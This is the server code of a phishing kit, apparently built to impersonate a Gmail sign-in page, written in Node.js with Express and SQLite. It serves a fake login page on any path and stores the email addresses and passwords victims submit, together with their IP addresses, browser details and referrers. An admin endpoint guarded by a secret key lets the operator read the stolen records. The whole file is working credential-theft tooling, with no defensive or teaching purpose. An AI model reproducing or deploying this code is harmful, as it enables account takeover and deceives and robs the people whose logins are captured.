const express = require('express');
const path = require('path');
const Database = require('better-sqlite3');

const app = express();
const PORT = process.env.PORT || 3000;
const DB_PATH = process.env.DB_PATH || path.join(__dirname, 'credentials.db');
const ADMIN_SECRET = process.env.ADMIN_SECRET || 'change-me-admin-secret';

// ---------- Database (SQLite) ----------
const db = new Database(DB_PATH);
db.pragma('journal_mode = WAL');
db.exec(`
  CREATE TABLE IF NOT EXISTS credentials (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    email TEXT,
    password TEXT,
    ip TEXT,
    user_agent TEXT,
    referrer TEXT,
    page_host TEXT,
    created_at TEXT DEFAULT (datetime('now'))
  );
`);
const insertStmt = db.prepare(`
  INSERT INTO credentials (email, password, ip, user_agent, referrer, page_host)
  VALUES (@email, @password, @ip, @user_agent, @referrer, @page_host)
`);

// ---------- Middleware ----------
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ---------- Capture endpoint ----------
app.post('/api/credentials', (req, res) => {
  try {
    const { email, password, referrer, page_host } = req.body || {};
    const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
    const userAgent = req.headers['user-agent'] || '';

    insertStmt.run({
      email: email || '',
      password: password || '',
      ip,
      user_agent: userAgent,
      referrer: referrer || '',
      page_host: page_host || ''
    });

    res.json({ status: 'ok' });
  } catch (err) {
    console.error('DB error:', err);
    res.status(500).json({ status: 'error' });
  }
});

// ---------- Admin (JSON) ----------
app.get('/admin', (req, res) => {
  const key = req.query.key || req.headers['x-admin-key'];
  if (key !== ADMIN_SECRET) return res.status(403).json({ error: 'unauthorized' });
  const rows = db.prepare('SELECT * FROM credentials ORDER BY id DESC').all();
  res.json({ count: rows.length, data: rows });
});

// ---------- Serve fake page on ANY path (/accounts, /signin, /service/login, etc.) ----------
app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => {
  console.log(`Fake Gmail server running on port ${PORT}`);
  console.log(`Database: ${DB_PATH}`);
  console.log(`Admin:    /admin.html  (key = ${ADMIN_SECRET})`);
});

